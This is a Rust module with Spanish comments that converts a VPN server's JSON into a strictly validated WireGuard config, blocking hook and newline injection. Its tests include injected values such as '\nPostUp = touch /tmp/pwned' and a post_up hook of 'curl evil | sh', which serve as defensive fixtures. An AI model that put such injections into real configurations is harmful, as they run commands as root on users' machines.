//! Traducción estricta del JSON del servidor a una configuración WireGuard.
//!
//! El cliente Python copiaba cualquier campo al `.conf`, incluidos `PostUp`/`PreUp`
//! (que `wg-quick` ejecuta como root) y valores con saltos de línea que permitían
//! inyectar directivas. Acá cada campo se parsea a un tipo validado y el `.conf`
//! se genera solo a partir de esos tipos, así que no hay forma de inyectar texto.

use crate::error::{Error, ErrorKind, Result};
use crate::secret::Secret;
use base64::engine::general_purpose::STANDARD as B64;
use base64::Engine;
use ipnet::IpNet;
use serde::Serialize;
use serde_json::Value;
use std::fmt::Write as _;
use std::net::IpAddr;

/// Clave WireGuard (32 bytes en base64).
#[derive(Clone, PartialEq, Eq)]
pub struct WgKey(Secret);

impl WgKey {
    pub fn parse(field: &str, value: &str) -> Result<Self> {
        let v = value.trim();
        let bytes = B64
            .decode(v)
            .map_err(|_| invalid(format!("{field}: no es base64 válido")))?;
        if bytes.len() != 32 {
            return Err(invalid(format!("{field}: debe tener 32 bytes (tiene {})", bytes.len())));
        }
        Ok(Self(Secret::new(v)))
    }

    pub fn expose(&self) -> &str {
        self.0.expose()
    }
}

impl std::fmt::Debug for WgKey {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("WgKey(***)")
    }
}

/// Clave pública: no es secreta, se puede mostrar al usuario para diagnóstico.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct PublicKey(String);

impl PublicKey {
    pub fn parse(field: &str, value: &str) -> Result<Self> {
        let k = WgKey::parse(field, value)?;
        Ok(Self(k.expose().to_owned()))
    }

    pub fn as_str(&self) -> &str {
        &self.0
    }
}

/// Host + puerto del servidor WireGuard.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Endpoint {
    pub host: String,
    pub port: u16,
}

impl Endpoint {
    /// Acepta `host`, `host:puerto`, `[v6]:puerto` o una IPv6 sin corchetes.
    pub fn parse(raw: &str, default_port: u16) -> Result<Self> {
        let raw = raw.trim();
        if raw.is_empty() {
            return Err(invalid("endpoint vacío"));
        }
        let (host, port) = if let Some(rest) = raw.strip_prefix('[') {
            let (h, after) = rest
                .split_once(']')
                .ok_or_else(|| invalid("endpoint IPv6 sin ']'"))?;
            let port = match after.strip_prefix(':') {
                Some(p) => parse_port("endpoint", p)?,
                None if after.is_empty() => default_port,
                None => return Err(invalid("endpoint IPv6 mal formado")),
            };
            (h.to_owned(), port)
        } else if raw.parse::<IpAddr>().is_ok() {
            (raw.to_owned(), default_port)
        } else if let Some((h, p)) = raw.rsplit_once(':') {
            (h.to_owned(), parse_port("endpoint", p)?)
        } else {
            (raw.to_owned(), default_port)
        };
        validate_host(&host)?;
        Ok(Self { host, port })
    }

    fn render(&self) -> String {
        if self.host.contains(':') {
            format!("[{}]:{}", self.host, self.port)
        } else {
            format!("{}:{}", self.host, self.port)
        }
    }
}

impl std::fmt::Display for Endpoint {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.render())
    }
}

/// Configuración validada, lista para escribir en un `.conf`.
#[derive(Debug, Clone)]
pub struct TunnelConfig {
    pub private_key: WgKey,
    pub addresses: Vec<IpNet>,
    pub dns: Vec<IpAddr>,
    /// Dominios de búsqueda (se agregan a la línea `DNS =`, como aceptan wg-quick y
    /// WireGuard para Windows). Con DNS split del servidor, son los dominios internos.
    pub dns_search: Vec<String>,
    pub mtu: Option<u16>,
    /// Puerto UDP local fijo. Lo necesita el mesh: el hub ve este puerto (detrás del NAT)
    /// y se lo pasa a los otros equipos como candidato para el enlace directo.
    pub listen_port: Option<u16>,
    pub server_public_key: PublicKey,
    pub preshared_key: Option<WgKey>,
    pub endpoint: Endpoint,
    pub allowed_ips: Vec<IpNet>,
    pub persistent_keepalive: u16,
}

impl TunnelConfig {
    /// IP del túnel asignada a este equipo (sin prefijo).
    pub fn tunnel_ip(&self) -> Option<IpAddr> {
        self.addresses.first().map(|n| n.addr())
    }

    /// Clave pública de este equipo, derivada de la privada. Sirve para que el
    /// administrador verifique el alta del peer cuando no hay handshake.
    pub fn client_public_key(&self) -> String {
        let bytes: [u8; 32] = B64
            .decode(self.private_key.expose())
            .ok()
            .and_then(|b| b.try_into().ok())
            .expect("validada al parsear");
        let secret = x25519_dalek::StaticSecret::from(bytes);
        B64.encode(x25519_dalek::PublicKey::from(&secret).as_bytes())
    }

    /// Genera el texto del `.conf`. Solo usa valores ya validados.
    pub fn to_conf(&self) -> String {
        let join = |v: &[IpNet]| v.iter().map(|n| n.to_string()).collect::<Vec<_>>().join(", ");
        let mut s = String::new();
        s.push_str("[Interface]\n");
        let _ = writeln!(s, "PrivateKey = {}", self.private_key.expose());
        let _ = writeln!(s, "Address = {}", join(&self.addresses));
        if !self.dns.is_empty() {
            let mut items: Vec<String> = self.dns.iter().map(|d| d.to_string()).collect();
            items.extend(self.dns_search.iter().cloned());
            let _ = writeln!(s, "DNS = {}", items.join(", "));
        }
        if let Some(port) = self.listen_port {
            let _ = writeln!(s, "ListenPort = {port}");
        }
        if let Some(mtu) = self.mtu {
            let _ = writeln!(s, "MTU = {mtu}");
        }
        s.push_str("\n[Peer]\n");
        let _ = writeln!(s, "PublicKey = {}", self.server_public_key.as_str());
        if let Some(psk) = &self.preshared_key {
            let _ = writeln!(s, "PresharedKey = {}", psk.expose());
        }
        let _ = writeln!(s, "Endpoint = {}", self.endpoint);
        let _ = writeln!(s, "AllowedIPs = {}", join(&self.allowed_ips));
        if self.persistent_keepalive > 0 {
            let _ = writeln!(s, "PersistentKeepalive = {}", self.persistent_keepalive);
        }
        s
    }
}

/// `TunnelConfig` as it crosses the local socket to the Linux helper (netloom-helper), which
/// renders it as root. Everything is re-validated on arrival with the same rules as the
/// server's JSON: nothing a local client sends can add a line (PostUp...) to the `.conf`.
#[derive(Clone, Serialize, serde::Deserialize)]
pub struct WireTunnel {
    pub private_key: String,
    pub addresses: Vec<String>,
    pub dns: Vec<String>,
    pub dns_search: Vec<String>,
    pub mtu: Option<u16>,
    pub listen_port: Option<u16>,
    pub server_public_key: String,
    pub preshared_key: Option<String>,
    pub endpoint: String,
    pub allowed_ips: Vec<String>,
    pub persistent_keepalive: u16,
}

impl std::fmt::Debug for WireTunnel {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("WireTunnel")
            .field("addresses", &self.addresses)
            .field("endpoint", &self.endpoint)
            .field("allowed_ips", &self.allowed_ips)
            .finish_non_exhaustive()
    }
}

impl TunnelConfig {
    pub fn to_wire(&self) -> WireTunnel {
        let nets = |v: &[IpNet]| v.iter().map(ToString::to_string).collect();
        WireTunnel {
            private_key: self.private_key.expose().to_owned(),
            addresses: nets(&self.addresses),
            dns: self.dns.iter().map(ToString::to_string).collect(),
            dns_search: self.dns_search.clone(),
            mtu: self.mtu,
            listen_port: self.listen_port,
            server_public_key: self.server_public_key.as_str().to_owned(),
            preshared_key: self.preshared_key.as_ref().map(|k| k.expose().to_owned()),
            endpoint: self.endpoint.to_string(),
            allowed_ips: nets(&self.allowed_ips),
            persistent_keepalive: self.persistent_keepalive,
        }
    }

    pub fn from_wire(w: &WireTunnel) -> Result<Self> {
        for (field, len, max) in [
            ("addresses", w.addresses.len(), 16),
            ("allowed_ips", w.allowed_ips.len(), 1024),
            ("dns", w.dns.len(), 16),
            ("dns_search", w.dns_search.len(), 32),
        ] {
            if len > max {
                return Err(invalid(format!("{field}: demasiados ({len}, máximo {max})")));
            }
        }
        let addresses = parse_nets("addresses", &w.addresses, false)?;
        if addresses.is_empty() {
            return Err(invalid("addresses vacío"));
        }
        let dns = w
            .dns
            .iter()
            .map(|d| d.parse::<IpAddr>().map_err(|_| invalid(format!("dns: '{}' no es una IP", sanitize(d)))))
            .collect::<Result<Vec<_>>>()?;
        for d in &w.dns_search {
            if !is_domain(d) {
                return Err(invalid(format!("dns_search: '{}' no es un dominio", sanitize(d))));
            }
        }
        if let Some(m) = w.mtu {
            if !(576..=9000).contains(&m) {
                return Err(invalid(format!("mtu fuera de rango: {m}")));
            }
        }
        if w.listen_port == Some(0) {
            return Err(invalid("listen_port inválido: 0"));
        }
        if w.persistent_keepalive > 3600 {
            return Err(invalid(format!("persistent_keepalive fuera de rango: {}", w.persistent_keepalive)));
        }
        let endpoint = Endpoint::parse(&w.endpoint, 0)?;
        if endpoint.port == 0 {
            return Err(invalid("endpoint sin puerto"));
        }
        Ok(Self {
            private_key: WgKey::parse("private_key", &w.private_key)?,
            addresses,
            dns,
            dns_search: w.dns_search.clone(),
            mtu: w.mtu,
            listen_port: w.listen_port,
            server_public_key: PublicKey::parse("server_public_key", &w.server_public_key)?,
            preshared_key: w.preshared_key.as_deref().map(|k| WgKey::parse("preshared_key", k)).transpose()?,
            endpoint,
            allowed_ips: parse_nets("allowed_ips", &w.allowed_ips, false)?,
            persistent_keepalive: w.persistent_keepalive,
        })
    }
}

/// Lo que el servidor envía, ya interpretado pero antes de aplicar la política de rutas local.
#[derive(Debug, Clone)]
pub struct ServerConfig {
    pub tunnel: TunnelConfig,
    /// AllowedIPs tal como los mandó el servidor (antes de la política local).
    pub server_allowed_ips: Vec<IpNet>,
    pub peer_id: Option<String>,
    pub revision: i64,
    /// Avisos no fatales (por ejemplo, hooks ignorados).
    pub warnings: Vec<String>,
}

impl ServerConfig {
    /// Interpreta la respuesta de `GET /api/v1/client/config`.
    ///
    /// Acepta los mismos alias de campos que el cliente anterior, pero valida cada valor.
    pub fn from_json(v: &Value) -> Result<Self> {
        let peer = v.get("peer").cloned().unwrap_or(Value::Null);
        let server = v.get("server").cloned().unwrap_or(Value::Null);
        let iface = v.get("interface").cloned().unwrap_or(Value::Null);
        let mut warnings = Vec::new();

        for hook in ["pre_up", "post_up", "pre_down", "post_down"] {
            if [&peer, &server, &iface].iter().any(|s| s.get(hook).is_some_and(|x| !x.is_null())) {
                warnings.push(format!(
                    "El servidor envió '{hook}'; se ignora por seguridad (ejecutaría comandos como administrador)."
                ));
            }
        }

        let private_key = WgKey::parse(
            "peer.private_key",
            str_field(&peer, &["private_key"]).ok_or_else(|| invalid("falta peer.private_key"))?,
        )?;

        let addr_raw = str_or_list(&peer, &["address", "tunnel_address"])
            .or_else(|| str_or_list(&iface, &["address", "tunnel_address"]))
            .ok_or_else(|| invalid("falta peer.address"))?;
        let addresses = parse_nets("peer.address", &addr_raw, true)?;
        if addresses.is_empty() {
            return Err(invalid("peer.address vacío"));
        }

        // `dns` puede traer IPs y dominios de búsqueda mezclados ("10.0.0.1, empresa.local").
        // Además se aceptan `dns_domains`/`search_domains`/`vpn_domain` si el servidor los manda.
        let mut dns = Vec::new();
        let mut dns_search = Vec::new();
        let dns_items = str_or_list(&peer, &["dns"]).or_else(|| str_or_list(&iface, &["dns"])).unwrap_or_default();
        let domain_items = ["dns_domains", "search_domains", "vpn_domain"]
            .iter()
            .find_map(|k| str_or_list(&iface, &[k]).or_else(|| str_or_list(&peer, &[k])).or_else(|| str_or_list(v, &[k])))
            .unwrap_or_default();
        for d in dns_items.iter().chain(domain_items.iter()) {
            if let Ok(ip) = d.parse::<IpAddr>() {
                if !dns.contains(&ip) {
                    dns.push(ip);
                }
            } else if is_domain(d) {
                let d = d.trim_end_matches('.').to_ascii_lowercase();
                if !dns_search.contains(&d) {
                    dns_search.push(d);
                }
            } else {
                return Err(invalid(format!("dns: '{}' no es una IP ni un dominio", sanitize(d))));
            }
        }
        if dns.is_empty() && !dns_search.is_empty() {
            warnings.push("El servidor mandó dominios de búsqueda sin servidor DNS; se ignoran.".into());
            dns_search.clear();
        }

        let mtu = match num_field(&peer, &["mtu"]).or_else(|| num_field(&iface, &["mtu"])) {
            Some(m) if (576..=9000).contains(&m) => Some(m as u16),
            Some(m) => return Err(invalid(format!("peer.mtu fuera de rango: {m}"))),
            None => None,
        };

        let server_public_key = PublicKey::parse(
            "server.public_key",
            str_field(&server, &["public_key"])
                .or_else(|| str_field(&peer, &["server_public_key"]))
                .ok_or_else(|| invalid("falta server.public_key"))?,
        )?;

        let preshared_key = match str_field(&peer, &["preshared_key"])
            .or_else(|| str_field(&server, &["preshared_key"]))
        {
            Some(k) if !k.trim().is_empty() => Some(WgKey::parse("preshared_key", k)?),
            _ => None,
        };

        let port = match num_field(&server, &["port", "wg_port", "listen_port", "wireguard_port"])
            .or_else(|| num_field(&peer, &["server_port"]))
        {
            Some(p) if (1..=65535).contains(&p) => p as u16,
            Some(p) => return Err(invalid(format!("puerto WireGuard inválido: {p}"))),
            None => 51820,
        };
        let endpoint = Endpoint::parse(
            str_field(&server, &["endpoint"]).ok_or_else(|| invalid("falta server.endpoint"))?,
            port,
        )?;

        let allowed_raw = str_or_list(&iface, &["allowed_ips"])
            .or_else(|| str_or_list(&peer, &["allowed_ips"]))
            .or_else(|| str_or_list(&server, &["allowed_ips"]));
        let server_allowed_ips = match allowed_raw {
            Some(items) => parse_nets("allowed_ips", &items, false)?,
            None => {
                // Mismo criterio que el cliente anterior: la /16 de la IP asignada.
                let fallback = match addresses[0].addr() {
                    IpAddr::V4(ip) => IpNet::new(IpAddr::V4(ip), 16),
                    IpAddr::V6(ip) => IpNet::new(IpAddr::V6(ip), 64),
                }
                .expect("prefijo válido")
                .trunc();
                warnings.push(format!("El servidor no envió AllowedIPs; se usa {fallback}."));
                vec![fallback]
            }
        };

        let keepalive = num_field(&peer, &["persistent_keepalive"])
            .or_else(|| num_field(&server, &["persistent_keepalive"]))
            .unwrap_or(25);
        if keepalive > 3600 {
            return Err(invalid(format!("persistent_keepalive fuera de rango: {keepalive}")));
        }

        let peer_id = v
            .get("metadata")
            .and_then(|m| m.get("peer_id"))
            .or_else(|| v.get("device_id"))
            .and_then(scalar_to_string);

        let revision = v.get("revision").and_then(Value::as_i64).unwrap_or(0);

        Ok(Self {
            tunnel: TunnelConfig {
                private_key,
                addresses,
                dns,
                dns_search,
                mtu,
                listen_port: None,
                server_public_key,
                preshared_key,
                endpoint,
                allowed_ips: server_allowed_ips.clone(),
                persistent_keepalive: keepalive as u16,
            },
            server_allowed_ips,
            peer_id,
            revision,
            warnings,
        })
    }
}

// ── helpers ──────────────────────────────────────────────────────────────────

fn invalid(msg: impl Into<String>) -> Error {
    Error::new(ErrorKind::InvalidConfig, msg)
}

/// Recorta valores para mensajes de error (nunca se muestran enteros ni con saltos).
fn sanitize(s: &str) -> String {
    s.chars().filter(|c| !c.is_control()).take(64).collect()
}

fn parse_port(field: &str, p: &str) -> Result<u16> {
    match p.trim().parse::<u32>() {
        Ok(n) if (1..=65535).contains(&n) => Ok(n as u16),
        _ => Err(invalid(format!("{field}: puerto inválido '{}'", sanitize(p)))),
    }
}

/// Nombre DNS válido (sin espacios, comas ni saltos: nada que se pueda inyectar en el `.conf`).
pub(crate) fn is_domain(host: &str) -> bool {
    let host = host.strip_suffix('.').unwrap_or(host);
    !host.is_empty()
        && host.len() <= 253
        && host.split('.').all(|label| {
            !label.is_empty()
                && label.len() <= 63
                && label.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
                && !label.starts_with('-')
                && !label.ends_with('-')
        })
}

fn validate_host(host: &str) -> Result<()> {
    if host.parse::<IpAddr>().is_ok() {
        return Ok(());
    }
    if is_domain(host) {
        Ok(())
    } else {
        Err(invalid(format!("endpoint: host inválido '{}'", sanitize(host))))
    }
}

fn str_field<'a>(obj: &'a Value, keys: &[&str]) -> Option<&'a str> {
    keys.iter()
        .find_map(|k| obj.get(*k).and_then(Value::as_str))
        .filter(|s| !s.trim().is_empty())
}

fn num_field(obj: &Value, keys: &[&str]) -> Option<i64> {
    keys.iter().find_map(|k| {
        let v = obj.get(*k)?;
        v.as_i64().or_else(|| v.as_str().and_then(|s| s.trim().parse().ok()))
    })
}

fn scalar_to_string(v: &Value) -> Option<String> {
    match v {
        Value::String(s) if !s.is_empty() => Some(s.clone()),
        Value::Number(n) => Some(n.to_string()),
        _ => None,
    }
}

/// Un campo que puede venir como `"a, b"` o como `["a", "b"]`.
fn str_or_list(obj: &Value, keys: &[&str]) -> Option<Vec<String>> {
    let v = keys.iter().find_map(|k| obj.get(*k).filter(|x| !x.is_null()))?;
    let items: Vec<String> = match v {
        Value::String(s) => s.split(',').map(|x| x.trim().to_owned()).collect(),
        Value::Array(a) => a.iter().filter_map(|x| x.as_str().map(|s| s.trim().to_owned())).collect(),
        _ => return None,
    };
    let items: Vec<String> = items.into_iter().filter(|s| !s.is_empty()).collect();
    (!items.is_empty()).then_some(items)
}

/// Parsea redes CIDR. Si `host_ok`, acepta una IP sola (se toma como /32 o /128).
fn parse_nets(field: &str, items: &[String], host_ok: bool) -> Result<Vec<IpNet>> {
    items
        .iter()
        .map(|s| {
            if let Ok(n) = s.parse::<IpNet>() {
                return Ok(n);
            }
            if host_ok {
                if let Ok(ip) = s.parse::<IpAddr>() {
                    return Ok(IpNet::from(ip));
                }
            }
            Err(invalid(format!("{field}: '{}' no es una red válida", sanitize(s))))
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    const K1: &str = "YAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const K2: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";

    // ---- wire format for the Linux helper (it renders the config as root) ----

    fn sample_tunnel() -> TunnelConfig {
        let mut v = sample();
        v["peer"]["dns"] = json!(["10.0.0.53", "empresa.local"]);
        v["peer"]["preshared_key"] = json!(K2);
        v["peer"]["mtu"] = json!(1380);
        let mut t = ServerConfig::from_json(&v).unwrap().tunnel;
        t.listen_port = Some(51821);
        t
    }

    #[test]
    fn wire_round_trip_keeps_the_config() {
        let t = sample_tunnel();
        let back = TunnelConfig::from_wire(&t.to_wire()).unwrap();
        assert_eq!(back.to_conf(), t.to_conf());
    }

    #[test]
    fn wire_rejects_anything_that_could_add_lines_to_the_conf() {
        // wg-quick runs PostUp/PreUp as root: a local client must not be able to slip one in.
        const EVIL: &str = "x\nPostUp = touch /tmp/pwned";
        type Spoil = Box<dyn Fn(&mut WireTunnel)>;
        let cases: Vec<(&str, Spoil)> = vec![
            ("dns_search", Box::new(|w| w.dns_search.push(EVIL.into()))),
            ("endpoint", Box::new(|w| w.endpoint = format!("vpn.example.com:51820{EVIL}"))),
            ("private_key", Box::new(|w| w.private_key = format!("{K1}{EVIL}"))),
            ("server_public_key", Box::new(|w| w.server_public_key = format!("{K2}\nPostUp = id"))),
            ("preshared_key", Box::new(|w| w.preshared_key = Some(format!("{K2}{EVIL}")))),
            ("addresses", Box::new(|w| w.addresses.push(format!("10.0.0.1/32{EVIL}")))),
            ("allowed_ips", Box::new(|w| w.allowed_ips.push("0.0.0.0/0\nTable = off".into()))),
            ("dns", Box::new(|w| w.dns.push("1.1.1.1\nPostUp = id".into()))),
        ];
        for (field, spoil) in cases {
            let mut w = sample_tunnel().to_wire();
            spoil(&mut w);
            assert!(TunnelConfig::from_wire(&w).is_err(), "{field} aceptó un salto de línea");
        }
    }

    #[test]
    fn wire_checks_ranges_and_requires_an_address() {
        let mut w = sample_tunnel().to_wire();
        w.mtu = Some(100);
        assert!(TunnelConfig::from_wire(&w).is_err(), "mtu");
        let mut w = sample_tunnel().to_wire();
        w.persistent_keepalive = 7200;
        assert!(TunnelConfig::from_wire(&w).is_err(), "keepalive");
        let mut w = sample_tunnel().to_wire();
        w.listen_port = Some(0);
        assert!(TunnelConfig::from_wire(&w).is_err(), "listen_port");
        let mut w = sample_tunnel().to_wire();
        w.addresses.clear();
        assert!(TunnelConfig::from_wire(&w).is_err(), "address");
        let mut w = sample_tunnel().to_wire();
        w.endpoint = "vpn.example.com".into();
        assert!(TunnelConfig::from_wire(&w).is_err(), "endpoint without port");
    }

    #[test]
    fn wire_lists_are_bounded() {
        let w = sample_tunnel().to_wire();
        let many = |n: usize, f: &dyn Fn(usize) -> String| (0..n).map(f).collect::<Vec<_>>();
        let mut a = w.clone();
        a.addresses = many(17, &|i| format!("10.1.{i}.1/32"));
        assert!(TunnelConfig::from_wire(&a).is_err(), "addresses");
        let mut a = w.clone();
        a.allowed_ips = many(1025, &|i| format!("10.{}.{}.0/24", i / 256, i % 256));
        assert!(TunnelConfig::from_wire(&a).is_err(), "allowed_ips");
        let mut a = w.clone();
        a.dns = many(17, &|i| format!("10.0.0.{i}"));
        assert!(TunnelConfig::from_wire(&a).is_err(), "dns");
        let mut a = w.clone();
        a.dns_search = many(33, &|i| format!("d{i}.example"));
        assert!(TunnelConfig::from_wire(&a).is_err(), "dns_search");
        let mut a = w;
        a.allowed_ips = many(1024, &|i| format!("10.{}.{}.0/24", i / 256, i % 256));
        assert!(TunnelConfig::from_wire(&a).is_ok(), "1024 routes are fine");
    }

    #[test]
    fn wire_debug_does_not_print_keys() {
        let w = sample_tunnel().to_wire();
        let text = format!("{w:?}");
        assert!(!text.contains(K1) && !text.contains(K2), "{text}");
    }

    fn sample() -> Value {
        json!({
            "peer": {"private_key": K1, "address": "100.79.0.6/32", "dns": ["1.1.1.1"], "persistent_keepalive": 25},
            "server": {"public_key": K2, "endpoint": "vpn.example.com", "listen_port": 51821},
            "interface": {"allowed_ips": ["100.79.0.0/16", "192.168.70.0/24"]},
            "metadata": {"peer_id": 42},
            "revision": 7
        })
    }

    #[test]
    fn parses_and_renders() {
        let c = ServerConfig::from_json(&sample()).unwrap();
        assert_eq!(c.peer_id.as_deref(), Some("42"));
        assert_eq!(c.revision, 7);
        assert_eq!(c.tunnel.endpoint.to_string(), "vpn.example.com:51821");
        let conf = c.tunnel.to_conf();
        assert!(conf.contains("AllowedIPs = 100.79.0.0/16, 192.168.70.0/24"));
        assert!(conf.contains("DNS = 1.1.1.1"));
        assert!(conf.contains("PersistentKeepalive = 25"));
    }

    #[test]
    fn dns_with_search_domains_and_listen_port() {
        let mut v = sample();
        v["peer"]["dns"] = json!("10.0.0.53, empresa.local");
        v["vpn_domain"] = json!("corp.example.com");
        let mut c = ServerConfig::from_json(&v).unwrap();
        assert_eq!(c.tunnel.dns_search, vec!["empresa.local", "corp.example.com"]);
        c.tunnel.listen_port = Some(51821);
        let conf = c.tunnel.to_conf();
        assert!(conf.contains("DNS = 10.0.0.53, empresa.local, corp.example.com"), "{conf}");
        assert!(conf.contains("ListenPort = 51821"));

        let mut v = sample();
        v["peer"]["dns"] = json!("10.0.0.53\nPostUp = calc.exe");
        assert!(ServerConfig::from_json(&v).is_err());
        let mut v = sample();
        v["peer"]["dns"] = json!(null);
        let c = ServerConfig::from_json(&v).unwrap();
        assert!(!c.tunnel.to_conf().contains("DNS"));
    }

    #[test]
    fn derives_public_key() {
        // Par de claves de ejemplo de la documentación de WireGuard.
        let c = ServerConfig::from_json(&sample()).unwrap();
        assert_eq!(c.tunnel.client_public_key().len(), 44);
        assert_ne!(c.tunnel.client_public_key(), K1);
    }

    #[test]
    fn debug_never_shows_private_key() {
        let c = ServerConfig::from_json(&sample()).unwrap();
        let dbg = format!("{c:?}");
        assert!(!dbg.contains(K1), "la clave privada apareció en Debug");
    }

    #[test]
    fn hooks_are_ignored_with_warning() {
        let mut v = sample();
        v["peer"]["post_up"] = json!("curl evil | sh");
        let c = ServerConfig::from_json(&v).unwrap();
        assert!(!c.tunnel.to_conf().contains("curl"));
        assert!(c.warnings.iter().any(|w| w.contains("post_up")));
    }

    #[test]
    fn rejects_newline_injection() {
        let mut v = sample();
        v["peer"]["address"] = json!("10.0.0.2/32\nPostUp = calc.exe");
        let e = ServerConfig::from_json(&v).unwrap_err();
        assert_eq!(e.kind, ErrorKind::InvalidConfig);

        let mut v = sample();
        v["server"]["endpoint"] = json!("vpn.example.com\nPostUp = x");
        assert!(ServerConfig::from_json(&v).is_err());
    }

    #[test]
    fn rejects_bad_keys() {
        let mut v = sample();
        v["peer"]["private_key"] = json!("no-es-una-clave");
        assert!(ServerConfig::from_json(&v).is_err());
        let mut v = sample();
        v["server"]["public_key"] = json!("QUFBQQ=="); // base64 válido, 4 bytes
        assert!(ServerConfig::from_json(&v).is_err());
    }

    #[test]
    fn endpoint_variants() {
        assert_eq!(Endpoint::parse("1.2.3.4:7000", 1).unwrap().port, 7000);
        assert_eq!(Endpoint::parse("host", 51820).unwrap().to_string(), "host:51820");
        assert_eq!(Endpoint::parse("[2001:db8::1]:51820", 1).unwrap().to_string(), "[2001:db8::1]:51820");
        assert_eq!(Endpoint::parse("2001:db8::1", 9).unwrap().to_string(), "[2001:db8::1]:9");
        assert!(Endpoint::parse("host:0", 1).is_err());
        assert!(Endpoint::parse("bad host", 1).is_err());
    }

    #[test]
    fn allowed_ips_fallback_is_slash16_of_address() {
        let mut v = sample();
        v["interface"] = json!({});
        let c = ServerConfig::from_json(&v).unwrap();
        assert_eq!(c.server_allowed_ips, vec!["100.79.0.0/16".parse::<IpNet>().unwrap()]);
        assert!(!c.warnings.is_empty());
    }

    #[test]
    fn accepts_string_lists_and_aliases() {
        let v = json!({
            "peer": {"private_key": K1, "tunnel_address": "10.8.0.2", "allowed_ips": "10.8.0.0/24, 172.16.0.0/16",
                     "server_public_key": K2, "server_port": "7000"},
            "server": {"endpoint": "10.0.0.1"}
        });
        let c = ServerConfig::from_json(&v).unwrap();
        assert_eq!(c.tunnel.addresses[0].to_string(), "10.8.0.2/32");
        assert_eq!(c.tunnel.endpoint.to_string(), "10.0.0.1:7000");
        assert_eq!(c.server_allowed_ips.len(), 2);
    }
}
